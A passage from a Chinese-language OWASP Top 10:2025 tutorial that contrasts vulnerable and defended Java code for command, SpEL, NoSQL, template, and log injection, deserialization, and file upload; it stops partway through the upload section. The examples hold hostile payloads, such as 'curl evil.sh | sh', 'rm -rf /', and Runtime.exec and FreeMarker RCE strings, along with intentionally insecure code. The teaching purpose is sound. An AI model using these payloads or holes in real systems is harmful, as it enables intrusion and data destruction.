# OWASP 视角的服务端应用安全：从注入到供应链

> 一句话概括：OWASP Top 10 是一张「风险地图」而不是漏洞清单——本文用这张地图给本库所有安全专题做一次全景定位，并把地图上没有专门文档覆盖的部分（注入家族、反序列化、文件安全、XXE、供应链、配置错误、安全运营与威胁建模）讲透。

预计阅读时间：大约 75 分钟

所属主题：[认证授权与安全常见面试题总结](summary.md)

本文以 **OWASP Top 10:2025（第 8 版，2025 年正式发布）** 为基线，逐项标注与 2021 版的口径变化；代码示例以 Java / Spring Boot 为主。总结文档给结论，本文给机制与证据：每个机制按「结论 → 机制 → 边界/代价 → 实践/追问」展开。越权（A01）、密码学（A04）、认证（A07）等有专题文档的条目，本文只给定位链接，不重复展开。

---

## 0. 阅读路线

| 读者 | 建议阅读 | 关注点 |
| --- | --- | --- |
| 初级（1 年内） | 1、2.1~2.2、4、7、速记 | 全景地图、「数据≠代码」直觉、上传四道防线、配置清单 |
| 中级（1~3 年） | 全部，重点 2.3~2.8、3、5、6 | 各注入面的漏洞写法 vs 防御写法、反序列化、XXE、供应链 |
| 高级（3 年+） | 3、6.3~6.4、8、9、10 | gadget chain 攻击链、CI/CD 加固、日志告警闭环、威胁建模、事件排查 |
| 选型/架构 | 1、6、7、9、10 | Top 10 怎么用、SBOM 与 SCA 选型、清单怎么落地、什么时候做威胁建模 |

目录：

1. OWASP 与 Top 10:2025：这份清单怎么读
2. 注入家族全景（A05）：数据为什么变成了代码
3. 不安全的反序列化（A08）：`readObject` 之后发生的事
4. 文件安全：上传与路径穿越
5. XXE：XML 解析器的安全开关（2025 年归入 A02）
6. 供应链安全（A03）：从「组件有洞」到「管道被投毒」
7. 安全配置错误（A02）：一张可落地的工程清单
8. A09 与安全运营：日志、告警与响应闭环
9. 威胁建模入门（A06）：STRIDE 与三个问题
10. 事件排查：从「可能被入侵」信号到最小权限收尾
11. 高频追问集
12. 参考资料

---

## 1. OWASP 与 Top 10:2025：这份清单怎么读

### 1.1 OWASP 是什么，Top 10 是什么

**结论**：OWASP（Open Worldwide Application Security Project，开放全球应用安全项目）是一个非营利基金会，产出大量安全标准与工具（Top 10、ASVS、Cheat Sheet 系列等）；其中 Top 10 是「面向开发者的标准安全意识文档」，代表业界对 Web 应用最关键安全风险的**广泛共识**。它排名的是**风险类别**（背后挂 CWE 弱点编号），不是具体的漏洞或 CVE。

**机制**：Top 10 怎么排出来的？2025 版官方方法论的关键句是「data-informed, but not blindly data-driven」（数据参考，但不盲从数据）：

- 数据来源：数十家机构贡献的**超过 280 万个受测应用**的数据集，共分析了 **589 个 CWE**，最终 **248 个 CWE** 分布进 10 个类别（平均每类约 25 个，上限 40 个）；数据时间窗为 2021~2024 年。
- 排名过程：先按贡献数据对 12 个候选类别排序，取前 8 名进入榜单；剩余 2 席由**社区问卷**提名——因为「数据本质上是看过去」，等一个弱点能被大规模自动化测试时，往往已经过去多年，还有些风险永远进不了测试数据（如设计缺陷）。2021 版的 A06 Insecure Design 与 2025 版的 A03 就是这样被问卷抬进来的。
- 为什么这个方法论重要：它解释了 Top 10 的两个「反直觉」——**数据上最高频的不一定排第一**（可测的才进数据），**数据上最低频的可能排前三**（如供应链，测不出来但一炸就是全量）。

**边界与代价**：Top 10 是意识文档，不是合规清单。OWASP 明确反对声称「工具能完整覆盖 Top 10」——访问控制（A01）和设计缺陷（A06）依赖人工评审与威胁建模，扫描器几乎测不出来。工程上更严格的落地标准是 ASVS（应用安全验证标准），Top 10 适合当「检查表的第一页」。

**追问：Top 10、ASVS、Cheat Sheet 什么关系？** Top 10 回答「哪些风险最重要」；ASVS 回答「做到什么程度算安全」（可验收的分级要求）；Cheat Sheet 回答「具体怎么写」（如 SQL 注入预防速查）。三者从粗到细，面试里能说出这个分工就是加分项。

### 1.2 2025 版三个变化与完整清单

2025 版相对 2021 版的结构变化（官方口径：两个新类别 + 一次合并）：

| 变化 | 内容 | 一句话解读 |
| --- | --- | --- |
| 合并 | SSRF（2021 的 A10）并入 A01 Broken Access Control | SSRF 本质是「服务端替攻击者发起它不该发起的请求」——绕过了访问控制中的信任边界 |
| 扩展为新类 | A03:2025 Software Supply Chain Failures 扩展自 A06:2021 Vulnerable and Outdated Components | 从「你的依赖有已知漏洞」扩展到「依赖、构建系统、分发基础设施整个生态被危害」 |
| 新类别 | A10:2025 Mishandling of Exceptional Conditions | 异常处理不当：错误处理、逻辑错误、fail-open 等 24 个 CWE |
| 更名 | A07 去掉 Identification（更聚焦认证本身）；A09 从 Monitoring 改为 Alerting | A09 的改名最值得记：**没有告警的高质量日志，对识别安全事件几乎没有价值** |

完整清单与逐项数据（官方引言页口径，版本：OWASP Top 10:2025）：

| 条目 | 名称 | 2021 位次 → 2025 位次 | CWE 数 | 受测应用占比 | 本库深入文档 |
| --- | --- | --- | --- | --- | --- |
| A01 | Broken Access Control | #1 → #1 | 40 | 3.73% | [访问控制与 RBAC](access-control-and-rbac.md)（越权归它深入） |
| A02 | Security Misconfiguration | #5 → #2 | 16 | 3.00% | 本文第 5、7 节 |
| A03 | Software Supply Chain Failures | 扩展自 A06:2021，新进 #3 | 5 | —（出现次数最少） | 本文第 6 节 |
| A04 | Cryptographic Failures | #2 → #4 | 32 | 3.80% | [密码学实践与坑](crypto-practice-and-pitfalls.md) |
| A05 | Injection | #3 → #5 | 38 | —（关联 CVE 最多） | 本文第 2 节 |
| A06 | Insecure Design | #4 → #6 | — | — | 本文第 9 节 |
| A07 | Authentication Failures | #7 → #7（更名） | 36 | — | [密码与凭据存储](password-and-credential-storage.md)、[认证基础与会话](auth-basics-and-session.md) |
| A08 | Software or Data Integrity Failures | #8 → #8 | — | — | 本文第 3 节（反序列化）、第 6 节（供应链交叉） |
| A09 | Security Logging & Alerting Failures | #9 → #9（更名） | 5 | — | 本文第 8 节 |
| A10 | Mishandling of Exceptional Conditions | 新进 #10 | 24 | — | 本文第 7.2 节交叉 |

> 注：A05 的映射 CWE 数官方两页不一致（引言页写 38、A05 详情页列 37），本文取引言页口径；其余数值均出自官方引言页。

几个值得记住的官方数据口径：A01 保持第一（40 个 CWE，是最大的类别）；A02 从第 5 升到第 2（配置驱动的应用越来越多，错误也跟着配置走）；A03 在数据中出现次数最少（只有 5 个 CWE，难以测试），但**对应 CVE 的平均可利用性与影响分数是全部类别中最高的**，且在社区问卷中被压倒性票选为最受关注——「罕见但致命」正是供应链风险的画像；A05 仍是关联 CVE 数量最多的类别（XSS 高频低危、SQL 注入低频高危）。

### 1.3 本库全景地图：Top 10 ↔ 文档分工

这张表是本文的核心价值：面试被问「OWASP Top 10 你了解多少」时，能用它把零散知识组织成一个体系。

| Top 10:2025 | 本库谁负责深入 | 交叉关系 |
| --- | --- | --- |
| A01 Broken Access Control | [访问控制与 RBAC](access-control-and-rbac.md) | SSRF 的请求侧细节在 [CORS 与 Web 网络安全](../network/cors-and-web-network-security.md) 7.1 |
| A02 Security Misconfiguration | **本文第 7 节**（服务端清单） | 安全响应头 8.2、CORS、WAF 在 network 专题；XXE 归 A02，见本文第 5 节 |
| A03 Supply Chain Failures | **本文第 6 节** | AI 供应链（提示注入进依赖、AI 代码引入恶意包）在 [AI Coding 安全与治理](../ai-coding/security-and-governance.md) |
| A04 Cryptographic Failures | [密码学实践与坑](crypto-practice-and-pitfalls.md) | 密码哈希（bcrypt/Argon2）归 [密码与凭据存储](password-and-credential-storage.md) |
| A05 Injection | **本文第 2 节**（注入家族全景） | SQL 注入与 MyBatis 预编译细节归 [MyBatis 动态 SQL 与注入](../backend/java/mybatis/dynamic-sql-and-injection.md)；XSS 转义与 CSP 归 [HTML 与前端安全](../frontend/html/html-and-security.md) |
| A06 Insecure Design | **本文第 9 节**（威胁建模入门） | 业务逻辑与限流设计散见限流熔断、幂等等专题 |
| A07 Authentication Failures | [密码与凭据存储](password-and-credential-storage.md)（认证失败清单归它） | 会话机制见 [认证基础与会话](auth-basics-and-session.md)、[JWT 深入](jwt-deep-dive.md)、[OAuth2 与 OIDC](oauth2-and-oidc.md)、[SSO 与身份联邦](sso-and-identity-federation.md)、[Spring Security 实践](spring-security-practice.md) |
| A08 Software or Data Integrity Failures | **本文第 3 节**（反序列化） | 更新通道/构建产物的完整性归第 6 节 |
| A09 Logging & Alerting Failures | **本文第 8 节** | — |
| A10 Mishandling of Exceptional Conditions | 本文第 7.2 节交叉（错误响应、fail-open） | API 层错误模型见 [API 安全设计](api-security-design.md) |

**边界**：A02 是一个「分布性」类别——官方映射里 CWE-942（过宽的跨域策略）也挂在这里，所以 CORS 属于 A02，但细节在 network 专题；本文第 7 节只覆盖「服务端自己能修」的配置错误。分工读法：**本篇是地图和未开垦区，其余专题是已建城池**。

---

## 2. 注入家族全景（A05）：数据为什么变成了代码

### 2.1 共同根因与判定式

**结论**：所有注入的共同根因是一句话——**把不可信数据当成了代码或指令的一部分，送进了「解释器」**。官方定义原文：注入漏洞允许不可信输入被发送给解释器（浏览器、数据库、命令行等），并导致解释器把输入的一部分当作命令执行。防御的第一原则同样只有一句：**保持数据与指令的分离**（keep data separate from commands and queries）——参数化查询、参数数组、结构化 API 全部是这一句话的实例化。

**机制**：用一个判定式可以把整个注入家族收进一张表——「**这个数据最终流进了哪个解释器？解释器怎么区分代码和数据？**」判定式失效（解释器无法区分，或开发者手工拼接绕过了分离机制）就是注入。于是每一条注入对应一个解释器：

```mermaid
flowchart LR
    IN["不可信输入"] --> P1["SQL/JPQL → 数据库"]
    IN --> P2["shell → 操作系统"]
    IN --> P3["SpEL/OGNL → 表达式引擎"]
    IN --> P4["MongoDB 查询 → BSON 解释器"]
    IN --> P5["模板引擎 → 模板编译器"]
    IN --> P6["LDAP filter → 目录服务"]
    IN --> P7["日志输出 → 日志系统/SIEM"]
    IN --> P8["HTML/JS → 浏览器（XSS，见 HTML 专题）"]
    P1 --> R["数据被当代码执行"]
    P2 --> R
    P3 --> R
    P4 --> R
    P5 --> R
    P6 --> R
    P7 --> R
    P8 --> R
```

**边界与代价**：黑名单过滤（过滤 `'`、`select` 等关键字）不是第一防御——解释器语法太灵活，转义与编码总会有遗漏的绕过路径，官方对「逃逸特殊字符」这类缓解手段的警告原话是 error-prone（易错）且在底层系统变化时不稳健。正确姿势是：**优先用结构化 API 消灭拼接**，过滤只作为纵深防御的补充。

### 2.2 注入家族全景表

| 注入类型 | 解释器 | 典型注入点/形态 | 根因 | 第一防御 | 本库深入文档 |
| --- | --- | --- | --- | --- | --- |
| SQL 注入 | SQL 引擎 | `id=1' or '1'='1` | 手拼 SQL（`${}`） | 预编译参数化（`#{}`） | [MyBatis 动态 SQL 与注入](../backend/java/mybatis/dynamic-sql-and-injection.md) |
| XSS | 浏览器 HTML/JS 引擎 | `<script>`、`javascript:` | 输出未转义 | 按上下文转义 + CSP | [HTML 与前端安全](../frontend/html/html-and-security.md) |
| OS 命令注入 | shell / 直接 exec | `; rm -rf /`、`` `cmd` `` | 拼命令字符串 | 参数数组、不进 shell | 本文 2.3 |
| 表达式注入（SpEL/OGNL） | 表达式引擎 | `T(java.lang.Runtime)...` | 用户输入当表达式求值 | SimpleEvaluationContext / 不求值 | 本文 2.4 |
| NoSQL 注入 | 数据库 BSON/JS 解释器 | `{"$ne":""}`、`$where` JS | 手拼查询 JSON / 用 `$where` | 类型安全查询构造器 | 本文 2.5 |
| 模板注入 SSTI | 模板编译器 | `<#assign ...?new()>` | 用户输入当模板源码 | 模板固定、数据传参 | 本文 2.6 |
| LDAP 注入 | LDAP 过滤器解释器 | `*`、`)(&` 破坏过滤结构 | 手拼 filter 字符串 | 参数化 + 转义特殊字符 | 本文表内 |
| 日志注入 / CRLF | 日志系统 / SIEM | 换行符伪造日志行 | 用户输入直写日志 | 清洗 CR/LF、结构化日志 | 本文 2.7 |
| XXE | XML 解析器 | `<!ENTITY xxe SYSTEM "file:///">` | 解析器允许外部实体 | 禁 DTD/外部实体 | 本文第 5 节（归 A02） |
| 提示注入 | LLM | 覆盖系统指令 | 上下文不可信 | AI 安全治理 | [AI Coding 安全与治理](../ai-coding/security-and-governance.md) |

**追问：为什么 XSS 也算注入？** A05:2025 的 38 个映射 CWE 里明确包含 CWE-79（XSS）。官方对注入的分层描述：XSS 是「高频低影响」，SQL 注入是「低频高影响」。面试角度：注入家族的判据不是「打到了服务器」，而是「数据进了某个解释器并被当代码」——浏览器也是一个解释器。

### 2.3 命令注入：Runtime.exec 与 ProcessBuilder 的差别

**结论**：命令注入的防御不是「过滤分号」，而是**不把用户数据送进 shell**——用参数数组直接 exec 目标程序，让操作系统的进程创建 API（而非 shell 解析器）接收参数。

**机制**：`Runtime.exec(String)` 的单字符串重载内部会按空白拆分参数，但**不经过 shell 语法解析**；真正的坑是两种写法：手工拼完整命令串，以及看似「规范」实则把控制权交回 shell 的写法：

```java
// ❌ 漏洞写法 1：拼接完整命令
String cmd = "convert " + userFile + " out.png";
Runtime.getRuntime().exec(cmd);          // userFile = "a.png; curl evil.sh | sh"

// ❌ 漏洞写法 2：用了参数数组，但把命令交给了 shell —— 一样注入
Runtime.getRuntime().exec(new String[]{"sh", "-c", "convert " + userFile + " out.png"});
// "参数数组"只是壳：sh -c 的参数会被 shell 完整解析，; | $( ) 全部生效

// ✅ 防御写法：参数数组 + 不进 shell
new ProcessBuilder("convert", userFile, "out.png").start();
// userFile 即使包含 "; rm -rf /" 也只是 convert 的一个普通文件名参数
```

对照要点：

| 写法 | 经过 shell 解析？ | 注入风险 |
| --- | --- | --- |
| `exec("cmd " + input)` 拼串 | 不经过（空白拆分），但语义破碎且不可控 | 高 |
| `exec({"sh", "-c", 拼接串})` | **经过**（`-c` 的参数就是 shell 脚本） | 高——最经典的「伪防御」 |
| `ProcessBuilder("cmd", arg1, arg2)` | 不经过 | 仅剩目标程序自身的参数解析风险 |

**边界与代价**：参数数组只消灭了 shell 元字符，**不消灭目标程序自身的参数语义**。GNU 工具的 `--` 开头选项、ImageMagick 老版本的文件处理漏洞、某些工具的 `@file` 语法，都可能把参数再次解释。所以完整的命令注入防御是三件事：参数数组不进 shell、输入白名单校验（扩展名/字符集）、尽量避免执行外部命令（能 library 化就 library 化）。

**追问：为什么「sh -c + 参数数组」是最常见的伪防御？** 因为代码看起来用了数组，code review 容易放行，但 `-c` 的语义就是「把下一个参数当 shell 脚本执行」，拼接的用户输入等于脚本内容。判据不是「参数在不在数组里」，而是「有没有一个解释器拿到完整语句」。

### 2.4 表达式注入：SpEL 与 OGNL

**结论**：表达式引擎的设计目标就是「把字符串当代码求值」，所以**用户输入永远不能进入表达式字符串**；必须动态求值时，用受限求值上下文（SpEL 的 `SimpleEvaluationContext`）关闭类型引用与构造器。

**机制**：SpEL 有两个求值上下文——`StandardEvaluationContext` 提供全部能力（类型引用 `T()`、构造器、bean 引用、方法调用），`SimpleEvaluationContext` 只暴露数据导航与有限的投影/选择：

```java
// ❌ 漏洞写法：用户输入拼进表达式，StandardEvaluationContext 全能力求值
String expr = "order.amount * " + userDiscount;   // userDiscount = "1; T(java.lang.Runtime).getRuntime().exec('calc')"
Object val = new SpelExpressionParser().parseExpression(expr)
        .getValue(new StandardEvaluationContext());   // 任意类加载、任意方法调用

// ✅ 防御写法 1：折扣不走表达式，走白名单数值
double discount = ALLOWED_DISCOUNTS.contains(userDiscount) ? parse(userDiscount) : 1.0;

// ✅ 防御写法 2：确需动态表达式时，用受限上下文（无 T()/构造器/bean 引用）
EvaluationContext ctx = SimpleEvaluationContext.forReadOnlyDataBinding().build();
Object safeVal = new SpelExpressionParser().parseExpression(expr).getValue(ctx);
```

| 上下文 | 类型引用 `T()` | 构造器 | bean 引用 | 适用 |
| --- | --- | --- | --- | --- |
| `StandardEvaluationContext` | 支持 | 支持 | 支持 | 仅内部可信表达式 |
| `SimpleEvaluationContext` | 不支持 | 不支持 | 不支持 | 数据绑定/受限动态求值 |

**边界与代价**：SpEL 注入的经典爆点是老版本 Spring 的参数绑定漏洞与各种「规则引擎」——业务方想要「可配置规则」，就让用户写表达式，等于让用户写代码。OGNL 同理（Struts2 的著名漏洞系列多与 OGNL 求值相关）。规则引擎类需求应该选受限 DSL 或结构化规则（条件表、决策表），而不是把通用表达式引擎直接暴露给外部输入。Spring 内部注解（如 `@Value("#{...}")`、`@PreAuthorize`）的表达式是开发者写的、可信的——与用户输入注入是两回事。

### 2.5 NoSQL 注入：MongoDB 的 `$where` 与操作符注入

**结论**：NoSQL 注入的形态是「值的位置变成了操作符/脚本」，两个入口：**手工拼接查询 JSON**（操作符注入）和 **`$where` 服务端 JavaScript**（JS 注入）。防御是「用驱动的类型安全查询构造器 + 不用 server-side JS」。

**机制**：

```java
// ❌ 漏洞写法 1：手拼查询 JSON（操作符注入）
String q = "{\"user\": \"" + user + "\", \"pwd\": \"" + pwd + "\"}";
Document doc = collection.find(BsonDocument.parse(q)).first();
// pwd = {"$ne": ""}  →  {"pwd": {"$ne": ""}}  →  密码非空即通过，等于免密登录

// ❌ 漏洞写法 2：$where 服务端 JS（把用户数据拼进脚本）
collection.find(new Document("$where", "this.user == '" + user + "'"));
// user = "x' || db.users.find()[0] || '"  →  任意 JS 在数据库进程内执行

// ✅ 防御写法：驱动构造器 —— 值固定编码为 BSON 字符串，不再是查询结构
Bson query = Filters.eq("user", user);   // pwd 里即便传 {"$ne":""} 也只是一个字符串值
collection.find(Filters.and(query, Filters.eq("pwd", hashedPwd))).first();
```

关键差异与 SQL 注入同构：**驱动参数化时，值按 BSON 字符串类型编码，`{"$ne": ""}` 失去了「操作符」的语法地位**——它只是字符串内容。

| 入口 | payload 形态 | 根因 | 防御 |
| --- | --- | --- | --- |
| 操作符注入 | 值的位置传 `{"$gt": ""}`、`{"$regex": "^a"}` | 拼接构造查询文档 | 类型安全构造器；入参 DTO 强类型校验 |
| `$where` 注入 | JS 表达式拼接 | server-side JS 解释器 | 禁用/不用 `$where`（新版 MongoDB 已移除 `$eval`、逐步收紧 server-side JS） |
| 盲注面 | `$regex` 逐字符探测 | 操作符注入的延伸 | 同上；查询限流 |

**边界与代价**：MongoDB 无统一 schema，很多团队直接把前端 JSON 透传给查询层——操作符注入在这里格外常见。防御清单：入口层做强类型 DTO（把「值」定义成字符串/数字而不是任意 JSON）、查询层只用构造器 API、生产环境关闭 server-side JS。

### 2.6 模板注入 SSTI：用户输入不能当模板源码

**结论**：模板注入（SSTI）的根因是**把用户输入当成模板源码去编译执行**——模板引擎的设计是「模板是受信代码、数据是传参」，一旦边界颠倒，用户就在服务端写代码。防御只有一条正道：模板固定，用户输入作为**数据模型**传入；没有「安全的动态模板」。

**机制**（以 FreeMarker 为例）：

```java
// ❌ 漏洞写法：用户输入作为模板源码编译
Template tpl = new Template("mail", new StringReader(userInput), cfg);   // cfg 是 FreeMarker Configuration
tpl.process(model, writer);
// payload：<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
// ?new() 实例化任意类 → 反射调用链到命令执行

// ✅ 防御写法：模板是开发者写死的资源，用户输入只进数据模型
Template tpl = cfg.getTemplate("mail_welcome.ftl");   // 模板来自代码库
Map<String, Object> model = Map.of("name", userInput); // 用户输入是变量值
tpl.process(model, writer);
```

| 场景 | 危险做法 | 正确做法 |
| --- | --- | --- |
| 邮件/通知文案定制 | 用户写整段模板 | 模板固定；用户只提供纯文本占位值 |
| 动态主题文案 | 从 DB 读用户提交的模板并渲染 | 纯文本字段 + 转义渲染；必须动态则上锁（见下） |
| 确需受限模板能力 | `?new()`、内建工具类 | `cfg.setNewBuiltinClassResolver(TemplateClassResolver.SAFER_RESOLVER)`（或 `ALLOWS_NOTHING_RESOLVER`）限制 `?new()` 可实例化的类 |

**边界与代价**：即便配了 `SAFER_RESOLVER`，模板语言本身仍能做循环、字符串处理、读变量——攻击面从 RCE 收窄为信息泄露/DoS，不是清零。Velocity、Thymeleaf 同理（Thymeleaf 片段表达式拼接用户输入是 Spring 生态的高发点）。判定式与 2.1 一致：**有没有解释器拿到了完整模板文本**。

### 2.7 日志注入与 CRLF

**结论**：用户输入直写日志，攻击者可以**伪造日志行**（CRLF 注入，CWE-117）污染审计、注入下游 SIEM 规则，极端案例就是 Log4Shell 那类「日志内容触发 lookup」的连锁反应。防御是「清洗控制字符 + 结构化日志」。

**机制**：

```java
// ❌ 漏洞写法：用户输入原样进日志
log.info("login failed, user={}", userInput);
// userInput = "alice\r\nINFO  audit: transfer ok, amount=999999"
// 日志文件里多出一行伪造的审计记录，下游基于日志的告警/风控被骗

// ✅ 防御写法 1：清洗换行等控制字符（最小实现）
log.info("login failed, user={}", sanitize(userInput));
static String sanitize(String s) {
    return s.replaceAll("[\r\n\t]", "_");   // 或转义为 \r \n 字面量
}

// ✅ 防御写法 2：结构化日志（JSON 字段），换行被编码进字段值，无法拆行
log.atInfo().addKeyValue("user", userInput).log("login failed");
```

**边界与代价**：清洗控制字符防的是「拆行伪造」，防不了日志系统自身的解释器行为——Log4Shell（CVE-2021-44228）正是「日志消息里的 `${jndi:...}` 被 Log4j 当 lookup 执行」。所以日志注入防御是组合拳：应用层清洗 + 日志框架保持升级（ lookup 限制/禁用）+ 结构化格式 + 下游 SIEM 把日志当数据而非脚本。成本角度：结构化日志还有利于检索与告警（见第 8 节），是本就值得做的事。

---

## 3. 不安全的反序列化（A08）：`readObject` 之后发生的事

### 3.1 原理概览：gadget chain 一句话

**结论**：Java 原生反序列化把字节流里的类描述直接恢复成对象，**恢复过程会自动执行目标类的 `readObject`/`readResolve` 等回调方法**——「执行代码」是机制内置的，不是漏洞补丁能拆掉的。当 classpath 上存在可串联的「gadget」（一组恰好能被反射调用链串到危险终点的方法），攻击者就能用序列化工具预构造字节流，实现远程代码执行（RCE）。一句话：**反序列化本身只是入口，杀伤力来自依赖库里的 gadget chain**。

**机制**（攻击链全景，水平高度抽象）：

```mermaid
flowchart LR
    A["攻击者构造恶意序列化字节流<br/>（工具自动编排 gadget 链）"] --> B["应用入口接收字节流<br/>HTTP 参数 / Cookie / MQ / RPC / 缓存 / 文件"]
    B --> C["ObjectInputStream.readObject()"]
    C --> D["流内描述的类被恢复<br/>readObject / readResolve / equals / compareTo 等回调自动执行"]
    D --> E["回调链在 classpath 中串联<br/>如 commons-collections Transformer 链<br/>Map.get → Transformer.transform → 反射调用"]
    E --> F["最终反射调用<br/>Runtime.exec / JNDI lookup / 类加载"]
    F --> G["RCE"]
```

四个关键点：

| 关键点 | 说明 |
| --- | --- |
| 入口广泛 | 凡是「字节流跨信任边界进来」的地方都可能触发：HTTP 参数、session 存储、MQ 消息体、RPC 框架（老版本 Hessian/Java 序列化模式）、Redis/本地缓存、文件上传的序列化对象 |
| 回调自动执行 | 这是 Java 序列化协议的设计：`Serializable` 类可以自定义恢复逻辑，攻击者利用的正是这些「恢复钩子」 |
| gadget 来自依赖 | 常见 gadget 链在 commons-collections、commons-beanutils 等广泛依赖里——**不升级依赖、反序列化就永远不安全**，这与供应链（第 6 节）在此交汇 |
| 利用有成熟工具 | 攻击侧存在公开的 gadget 编排工具（如 ysoserial），不需要攻击者手写字节流 |

**边界与代价**：gadget chain 能不能串起来取决于 classpath——同一个入口，换个应用可能打不出来。这让「渗透测试没打出来」完全不等于「没有漏洞」。这也是为什么防御不能只靠「清理依赖里的 gadget」这种移动靶，而要堵住入口。

### 3.2 防御清单：从「不用」到「白名单」

**结论**：防御的优先级是——**跨信任边界禁用原生反序列化（换 JSON 等无执行语义的格式）> 必须用时上白名单过滤（JEP 290 ObjectInputFilter）> 治理依赖里的 gadget**。

```java
// ❌ 漏洞写法：对不可信字节流直接 readObject
try (ObjectInputStream ois = new ObjectInputStream(new ByteArrayInputStream(bytes))) {
    Object obj = ois.readObject();      // gadget chain 在这里被触发
}

// ✅ 防御写法：ObjectInputFilter 白名单（JEP 290，JDK 9+；老版本需自行覆盖 resolveClass）
ObjectInputStream ois = new ObjectInputStream(new ByteArrayInputStream(bytes));
ois.setObjectInputFilter(ObjectInputFilter.Config.createFilter(
        "com.example.model.*;java.base/*;!*"));   // 只放行业务模型与基础类型，其余全部拒绝
Object obj = ois.readObject();
```

| 层级 | 措施 | 效果与边界 |
| --- | --- | --- |
| 格式层（首选） | 跨信任边界不用原生序列化：换 JSON/Protobuf 等纯数据格式 | 直接消灭「恢复钩子」；代价是已有二进制协议/缓存格式需要迁移 |
| 解析层 | `ObjectInputFilter` 白名单类名 | 拦住绝大多数 gadget（gadget 类通常不在白名单）；边界：白名单类自身若也是 gadget 则无效，需持续校验 |
| 依赖层 | 移除/升级带 gadget 的依赖 | 治本但缓慢，且依赖一直在变（移动靶），只作为纵深 |
| 隔离层 | 反序列化进程最小化权限、独立部署 | 即使 RCE 也限制横向（见第 10 节最小权限收尾） |

**实践**：存量系统排查「哪些地方在跨信任边界 readObject」——RPC 老协议、HTTP session 持久化（集群 session 复制）、本地缓存文件、MQ 消息体，逐一改造成显式字段协议。新系统直接在架构评审里禁止「不可信字节流 + ObjectInputStream」组合。

**追问：为什么「重签名/加密序列化流」不算防御？** 加密与签名保护的是传输机密性与完整性，但**攻击者拿到的是你自己的应用帮它反序列化的流**——只要能触碰入口（HTTP、MQ），流就是「合法通道送进来的恶意内容」。密钥在应用手里，攻击者借你的手执行。这是「认证 ≠ 授权」在数据格式层的同构问题。

### 3.3 fastjson autoType 事件口径

**结论**：fastjson 是国内「JSON 多态反序列化 → RCE」最典型的样本：`@type` 字段指定目标类，autoType 开启时任意类可被实例化赋值；防御历史是长达数年的「黑名单 ↔ 绕过」循环，最终官方口径收敛为 **safeMode（彻底禁用 autoType）或迁移 fastjson2**。

| 时间线（概览） | 事件/机制 | 口径说明 |
| --- | --- | --- |
| ≤ 1.2.24 | `@type` 反序列化默认可用，无限制 | 经典 RCE 利用面（JNDI 注入类 gadget 等） |
| 1.2.25 | 引入 `checkAutoType`，autoTypeSupport 默认关闭，防御走黑名单 | 「关闭开关」但配置残留/误开是常态 |
| 1.2.25 ~ 1.2.47 区间 | 黑名单多轮绕过（利用缓存/类加载机制等），补丁与绕过反复拉锯 | 社区安全研究口径，具体 CVE 不逐一列 |
| 1.2.68 | 引入 **safeMode**：完全禁用 autoType | 官方提供的根治开关 |
| 2022 | fastjson2 发布：架构重写，autoType 默认不启用 | 官方迁移方向 |

**机制**：autoType 的本质与 Jackson 的 default typing 相同——JSON 里带「类型元数据」，反序列化器按元数据实例化类。多态序列化是真实需求（接口字段、继承层次），风险全部来自「**类型元数据来自不可信输入**」。

**边界与代价**：fastjson 的教训有两个工程转化：其一，**黑名单防御在「可指定任意类」的模型里注定失败**——类名空间无限、绕过手法可再生，这也是它被写进反面教材的原因；其二，升级有理但配置要查——很多事故不是「版本旧」，而是 `AutoTypeSupport` 被业务为了兼容旧数据显式打开。处理存量：查配置、开 safeMode、排期迁移 fastjson2 或 Jackson 白名单模式。

### 3.4 Jackson 的 default typing：`enableDefaultTyping` 与它的替代品

**结论**：Jackson 的 `enableDefaultTyping()`（2.10 起 deprecated）开启多态反序列化且**不限制可实例化类型**，与 fastjson autoType 同风险；官方替代方案是 `activateDefaultTyping` + `PolymorphicTypeValidator` 白名单——把「允许哪些类」从隐式变成显式声明。

```java
// ❌ 危险写法（2.9.x 时代常见；2.10+ deprecated 但大量存量代码仍在用）
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping();
// 或等价的「看起来新、实则全放行」：
mapper.activateDefaultTyping(LaissezFaireSubTypeValidator.instance,
        ObjectMapper.DefaultTyping.NON_FINAL);   // LaissezFaire = 放行一切子类型

// ✅ 防御写法：显式白名单校验器
PolymorphicTypeValidator ptv = BasicPolymorphicTypeValidator.builder()
        .allowIfBaseType("com.example.model.")   // 只允许业务模型包下的多态
        .build();
ObjectMapper mapper = new ObjectMapper()
        .activateDefaultTyping(ptv, ObjectMapper.DefaultTyping.NON_FINAL,
                JsonTypeInfo.As.PROPERTY);
```

**机制与历史**：jackson-databind 曾因 default typing + 各种第三方 gadget 类出现长序列的 RCE 漏洞披露（2.9.x 时代密集爆发），防御演进路径是「内建黑名单（Deny-list SubTypeValidator）→ 2.10 引入 `PolymorphicTypeValidator` 机制」。黑名单路线的教训与 fastjson 一致；工程上的正确姿势是白名单。**边界**：`allowIfBaseType` 白名单里的类自己也要审——凡是「恢复钩子里带反射/求值」的类都可能成为新 gadget，白名单要跟着依赖治理走。多态 JSON 的正确姿势还包括：尽量不用 `@type` 元数据（用「字段判别器 + 手写反序列化」代替框架级多态）。

---

## 4. 文件安全：上传与路径穿越

### 4.1 上传四道防线

**结论**：文件上传的安全模型不是「校验通过就安全」，而是**四道独立防线的叠加**——每一道防一类绕过，缺任何一道都有对应的真实攻击形态。一句话：**客户端声明的类型不可信、文件名不可信、存储位置决定生死、下载方式决定是否被执行**。

**机制**：先看反面教材，把四个问题集中暴露：

```java
// ❌ 漏洞写法：四道防线全裸
@PostMapping("/upload")
public String upload(@RequestParam MultipartFile file) throws IOException {
    File dest = new File("/var/www/html/uploads/" + file.getOriginalFilename());
    // ① Content-Type/文件名由客户端声明，可伪装；② originalFilename 可含 ../ 与 .jsp
    file.transferTo(dest);               // ③ 存进了 Web 根：WebShell 可直接被容器执行
    return "/uploads/" + dest.getName(); // ④ 以原 URL 回显，攻击者拿到执行入口
}
```

四道防线逐道拆解：

| 防线 | 校验什么 | 防什么攻击 | 失效后果 |
| --- | --- | --- | --- |
| 1. 类型白名单 + 魔数 | 文件**真实内容**（magic bytes）+ 服务端白名单扩展名 | 伪装成图片的 JSP/HTML/WebShell、双扩展名（`a.jpg.jsp`）、`%00` 截断（老 JVM） | WebShell 落盘 |
| 2. 重命名存储 | 存储名由服务端生成（UUID 等），原名只作展示元数据 | 路径穿越覆盖任意文件、同名覆盖他人文件、特殊字符/编码歧义 | 覆盖系统文件、用户间文件污染 |
